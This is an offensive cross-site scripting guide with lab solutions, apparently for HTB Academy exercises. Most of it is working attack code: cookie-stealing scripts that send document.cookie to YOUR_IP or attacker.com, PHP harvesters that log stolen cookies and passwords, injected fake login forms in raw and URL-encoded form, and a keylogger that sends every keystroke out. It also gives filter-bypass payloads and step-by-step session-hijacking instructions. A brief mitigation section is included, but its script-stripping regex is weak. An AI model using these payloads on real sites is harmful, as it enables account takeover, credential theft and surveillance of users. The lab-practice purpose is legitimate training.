### XSS Guide: Techniques, Payloads, and Troubleshooting

#### Introduction to XSS Attacks

Cross-Site Scripting (XSS) is a common web security vulnerability that allows attackers to inject malicious scripts into web pages viewed by other users. This guide covers various techniques for exploiting XSS vulnerabilities, including cookie stealing, credential harvesting, keylogging, page defacement, and bypassing filters.

### 1. Cookie Stealing

**Payloads:**

- **Basic Payload:** 
  ```html
  <script>alert(document.cookie)</script>
  ```

- **Advanced Payload (Cookie Harvesting):**
  - `script.js`:
    ```javascript
    new Image().src='http://YOUR_IP/index.php?c='+document.cookie;
    ```
  
  - `index.php`:
    ```php
    <?php
    if (isset($_GET['c'])) {
        $list = explode(";", $_GET['c']);
        foreach ($list as $key => $value) {
            $cookie = urldecode($value);
            $file = fopen("cookies.txt", "a+");
            fputs($file, "Victim IP: {$_SERVER['REMOTE_ADDR']} | Cookie: {$cookie}\n");
            fclose($file);
        }
    }
    ?>
    ```

- **Deploying the Payload:**
  ```html
  <script src=http://YOUR_IP/script.js></script>
  ```

**Collecting Stolen Cookies:**
```bash
tail -f /tmp/tmpserver/cookies.txt
```
Example output:
```
Victim IP: 10.10.10.1 | Cookie: cookie=f904f93c949d19d870911bf8b05fe7b2
```

**Using Stolen Cookies:**
- Navigate to the target login page.
- Open Firefox Developer Tools (Shift+F9).
- Go to Storage tab.
- Click + to add new cookie.
- Set Name and Value from stolen cookie.
- Refresh the page to access the victim's account.

### 1.2 Alternative Cookie Stealing Methods

**Direct Navigation Method:**
```javascript
document.location='http://YOUR_IP/steal.php?cookie='+document.cookie;
```

**Image Loading Method (Stealthy):**
```javascript
new Image().src='http://YOUR_IP/index.php?c='+document.cookie;
```

**Fetch API Method:**
```javascript
fetch('http://YOUR_IP/steal.php?cookie='+document.cookie);
```

**XMLHttpRequest Method:**
```javascript
var xhr = new XMLHttpRequest();
xhr.open('GET', 'http://YOUR_IP/steal.php?cookie='+document.cookie);
xhr.send();
```

### 2. Credential Harvesting & Phishing Attack

#### Basic Fake Login Form:
```html
<script>
document.write('<h3>Please login to continue</h3>');
document.write('<form action=http://attacker.com/harvest.php>');
document.write('<input type="text" name="username" placeholder="Username">');
document.write('<input type="password" name="password" placeholder="Password">');
document.write('<input type="submit" value="Login">');
document.write('</form>');
</script>
```

#### Advanced Phishing Attack (HTB Academy Style)

**Complete Phishing Payload with Form Removal:**
```html
'><script>document.write('<h3>Please login to continue</h3><form action=http://ATTACKER_IP:PORT><input type="username" name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" name="submit" value="Login"></form>');document.getElementById('urlform').remove();</script><!--
```

**URL Encoded Phishing Payload:**
```url
%27%3E%3Cscript%3Edocument.write%28%27%3Ch3%3EPlease+login+to+continue%3C%2Fh3%3E%3Cform+action%3Dhttp%3A%2F%2FATTACKER_IP%3APORT%3E%3Cinput+type%3D%22username%22+name%3D%22username%22+placeholder%3D%22Username%22%3E%3Cinput+type%3D%22password%22+name%3D%22password%22+placeholder%3D%22Password%22%3E%3Cinput+type%3D%22submit%22+name%3D%22submit%22+value%3D%22Login%22%3E%3C%2Fform%3E%27%29%3Bdocument.getElementById%28%27urlform%27%29.remove%28%29%3B%3C%2Fscript%3E%3C%21--
```

**Complete Attack Workflow:**

1. **Setup Credential Harvesting Server:**
   ```bash
   mkdir /tmp/tmpserver
   cd /tmp/tmpserver
   ```

2. **Create `index.php` for credential capture:**
   ```php
   <?php
   if (isset($_GET['username']) && isset($_GET['password'])) {
       $file = fopen("creds.txt", "a+");
       fputs($file, "Username: {$_GET['username']} | Password: {$_GET['password']}\n");
       header("Location: http://SERVER_IP/phishing/index.php");
       fclose($file);
       exit();
   }
   ?>
   ```

3. **Start PHP listener:**
   ```bash
   sudo php -S 0.0.0.0:80
   ```

4. **Craft malicious URL (example):**
   ```url
   http://target.com/phishing/index.php?url=%27%3E%3Cscript%3Edocument.write%28%27%3Ch3%3EPlease+login+to+continue%3C%2Fh3%3E%3Cform+action%3Dhttp%3A%2F%2F10.10.14.55%3A80%3E%3Cinput+type%3D%22username%22+name%3D%22username%22+placeholder%3D%22Username%22%3E%3Cinput+type%3D%22password%22+name%3D%22password%22+placeholder%3D%22Password%22%3E%3Cinput+type%3D%22submit%22+name%3D%22submit%22+value%3D%22Login%22%3E%3C%2Fform%3E%27%29%3Bdocument.getElementById%28%27urlform%27%29.remove%28%29%3B%3C%2Fscript%3E%3C%21--
   ```

5. **Check captured credentials:**
   ```bash
   cat /tmp/tmpserver/creds.txt
   ```

### 3. Keylogger

**JavaScript Keylogger:**
```html
<script>
document.addEventListener('keypress', function(event) {
    fetch('http://attacker.com/keylog.php?key=' + event.key);
});
</script>
```

### 4. Page Defacement

**Modifying Page Content:**
```html
<script>
document.body.innerHTML = '<h1>Hacked by Attacker</h1>';
</script>
```

---

## XSS Prevention and Bypass Techniques

### Common Filters and Bypasses

- **Blocking `<script>` tags:**
  ```html
  <!-- Bypass with other tags -->
  <img src=x onerror=alert(1)>
  <svg onload=alert(1)>
  <iframe src=javascript:alert(1)>
  ```

- **Blocking `alert()` function:**
  ```html
  <!-- Alternative functions -->
  <script>confirm(1)</script>
  <script>prompt(1)</script>
  <script>console.log(1)</script>
  ```

- **Blocking quotes:**
  ```html
  <!-- Using backticks -->
  <script>alert`1`</script>

  <!-- Using String.fromCharCode -->
  <script>alert(String.fromCharCode(88,83,83))</script>
  ```

- **Case-sensitive filtering:**
  ```html
  <!-- Mixed case -->
  <ScRiPt>alert(1)</ScRiPt>
  <IMG SRC=x ONERROR=alert(1)>
  ```

- **Blocking form injection:**
  ```html
  <!-- Using DOM manipulation instead of direct HTML -->
  <script>
    var form = document.createElement('form');
    form.action = 'http://attacker.com';
    form.innerHTML = '<input name="user"><input type="password" name="pass">';
    document.body.appendChild(form);
  </script>
  ```

### HTML Context Escaping

- **Breaking out of attribute:**
  ```html
  " onmouseover="alert(1)
  '><script>alert(1)</script>'
  ```

- **Breaking out of HTML comment:**
  ```html
  --><script>alert(1)</script><!--
  ```

- **Breaking out of CDATA:**
  ```html
  ]]><script>alert(1)</script>
  ```

---

## Tools and Resources

### Testing Tools
```bash
# XSStrike - Advanced XSS detection
python xsstrike.py -u "target.com" --crawl

# Burp Suite Extensions
- XSS Validator
- Retire.js
- Reflected XSS

# Browser Extensions
- XSS Ray (Chrome)
- XSS Me (Firefox)
```

### Session Hijacking Tools
```bash
# XSS Hunter - Blind XSS detection platform
https://xsshunter.com/

# PHP Cookie Harvester (create manually)
<?php
if (isset($_GET['c'])) {
    $list = explode(";", $_GET['c']);
    foreach ($list as $key => $value) {
        $cookie = urldecode($value);
        $file = fopen("cookies.txt", "a+");
        fputs($file, "Victim IP: {$_SERVER['REMOTE_ADDR']} | Cookie: {$cookie}\n");
        fclose($file);
    }
}
?>

# Cookie Editor - Browser extension for cookie manipulation
- Cookie-Editor (Chrome/Firefox)
- EditThisCookie (Chrome)

# Netcat listener for quick testing
nc -lvnp 80
```

### Payload Repositories
- **PayloadAllTheThings** - XSS section
- **PayloadBox** - XSS payloads
- **OWASP XSS Filter Evasion** - Bypass techniques
- **PortSwigger XSS Cheat Sheet** - Browser-specific payloads

### Vulnerable Practice Sites
- **DVWA** - Damn Vulnerable Web Application
- **bWAPP** - Buggy Web Application
- **WebGoat** - OWASP WebGoat
- **XSS Game** - Google XSS Challenge

---

## Detection and Mitigation

### Security Headers
```bash
# Content Security Policy
Content-Security-Policy: default-src 'self'

# X-XSS-Protection (legacy)
X-XSS-Protection: 1; mode=block

# X-Content-Type-Options
X-Content-Type-Options: nosniff
```

### Secure Coding Practices
```javascript
// Input validation
function sanitizeInput(input) {
    return input.replace(/<script\b[^<]*(?:(?!<\/script>)<[^<]*)*<\/script>/gi, '');
}

// Output encoding
function escapeHtml(text) {
    return text
        .replace(/&/g, "&amp;")
        .replace(/</g, "&lt;")
        .replace(/>/g, "&gt;")
        .replace(/"/g, "&quot;")
        .replace(/'/g, "&#039;");
}
```

---

## HTB Academy Lab Solutions

### Question Examples

**Cookie Stealing Payload:**
```html
<script>alert(document.cookie)</script>
```

**DOM XSS with innerHTML:**
```html
<img src="" onerror=alert(document.cookie)>
```

**Reflected XSS in URL parameter:**
```bash
http://target.com/index.php?task=<script>alert(document.cookie)</script>
```

**Phishing Attack (HTB Academy Labs):**
```html
# Raw payload for phishing exercise
'><script>document.write('<h3>Please login to continue</h3><form action=http://YOUR_IP:PORT><input type="username" name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" name="submit" value="Login"></form>');document.getElementById('urlform').remove();</script><!--

# URL encoded for browser
http://SERVER_IP/phishing/index.php?url=%27%3E%3Cscript%3Edocument.write%28%27%3Ch3%3EPlease+login+to+continue%3C%2Fh3%3E%3Cform+action%3Dhttp%3A%2F%2FYOUR_IP%3APORT%3E%3Cinput+type%3D%22username%22+name%3D%22username%22+placeholder%3D%22Username%22%3E%3Cinput+type%3D%22password%22+name%3D%22password%22+placeholder%3D%22Password%22%3E%3Cinput+type%3D%22submit%22+name%3D%22submit%22+value%3D%22Login%22%3E%3C%2Fform%3E%27%29%3Bdocument.getElementById%28%27urlform%27%29.remove%28%29%3B%3C%2Fscript%3E%3C%21--
```

**Session Hijacking Lab (HTB Academy):**
```bash
# Step 1: Test blind XSS detection payloads
<script src=http://YOUR_IP/fullname></script>
<script src=http://YOUR_IP/username></script>  
<script src=http://YOUR_IP/website></script>

# Step 2: Create script.js for cookie stealing
new Image().src='http://YOUR_IP/index.php?c='+document.cookie;

# Step 3: Use working payload with script.js
<script src=http://YOUR_IP/script.js></script>

# Step 4: Check stolen cookies
cat cookies.txt
# Output: Victim IP: 10.10.10.1 | Cookie: cookie=f904f93c949d19d870911bf8b05fe7b2

# Step 5: Use cookie in Firefox Developer Tools (Shift+F9)
# Storage tab > Add cookie > Set Name: cookie, Value: f904f93c949d19d870911bf8b05fe7b2
```

**XSS Discovery Exercise Solutions:**
```bash
# Finding vulnerable parameter
# Answer: email (example from HTB labs)

# Finding XSS type  
# Answer: reflected (example from HTB labs)
```

---

## XSS Troubleshooting & Common Mistakes

### Phishing Attack Issues

**Problem: Payload not working**
```bash
# Check 1: Basic XSS first
<script>alert(1)</script>

# Check 2: Verify IP address
ip a | grep tun0
ifconfig tun0

# Check 3: URL encoding
# Use Burp Suite or online URL encoder
```

**Problem: PWNIP:PWNPO placeholders**
```html
# ❌ WRONG - Using placeholders from tutorial
action=http://PWNIP:PWNPO

# ✅ CORRECT - Using your actual IP
action=http://10.10.14.55:8080
```

**Problem: Server not receiving credentials**
```bash
# Check if PHP server is running
sudo netstat -tlnp | grep :8080

# Check server logs
tail -f /var/log/apache2/access.log

# Test with netcat first
sudo nc -lvnp 8080
```

**Problem: Form not appearing**
```html
# Debug: Check browser console (F12)
# Look for JavaScript errors

# Check page source for payload injection
View Source or Ctrl+U
```

### Session Hijacking Issues

**Problem: No requests to server during blind XSS testing**
```bash
# Check 1: Server is running
sudo php -S 0.0.0.0:80

# Check 2: Firewall allowing connections
sudo ufw allow 80

# Check 3: Test with simple HTTP request
curl http://YOUR_IP

# Check 4: Try different payload variations
'><script src=http://YOUR_IP/test></script>
"><script src=http://YOUR_IP/test></script>
```

**Problem: Script.js not loading**
```bash
# Check file exists in server directory
ls -la /tmp/tmpserver/script.js

# Check file permissions
chmod 644 script.js

# Test direct access
curl http://YOUR_IP/script.js
```

**Problem: Cookies not being captured**
```javascript
// Debug: Check if document.cookie contains anything
console.log(document.cookie);

// Alternative cookie stealing methods
new Image().src='http://YOUR_IP/test?cookie='+document.cookie;
fetch('http://YOUR_IP/steal?c='+document.cookie);
```

**Problem: Cookie injection not working**
```bash
# Check cookie format in browser
# Format should be: Name=Value
# Example: cookie=f904f93c949d19d870911bf8b05fe7b2

# Clear browser cookies first
# Then add stolen cookie
# Refresh page to test access
```

### Common Payload Encoding Issues

**URL Encoding Problems:**
```bash
# Spaces must be encoded as %20 or +
Please login to continue
# Becomes:
Please+login+to+continue

# Special characters must be encoded
< = %3C
> = %3E
" = %22
' = %27
```

**JavaScript String Escaping:**
```javascript
// ❌ WRONG - Unescaped quotes
document.write('<form action="http://attacker.com">');

// ✅ CORRECT - Escaped quotes
document.write('<form action=http://attacker.com>');
```

### Debugging XSS Payloads

**Step-by-step debugging:**
1. Test basic XSS: `<script>alert(1)</script>`
2. Test with URL parameter: `?task=<script>alert(document.cookie)</script>`
3. Verify IP address and port.
4. Use Burp Suite or online URL encoder for proper encoding.

---

This guide provides a comprehensive overview of XSS attacks, including various payloads, bypass techniques, and troubleshooting tips. For more detailed information and hands-on practice, refer to the resources mentioned above. 

Happy hacking! 🚀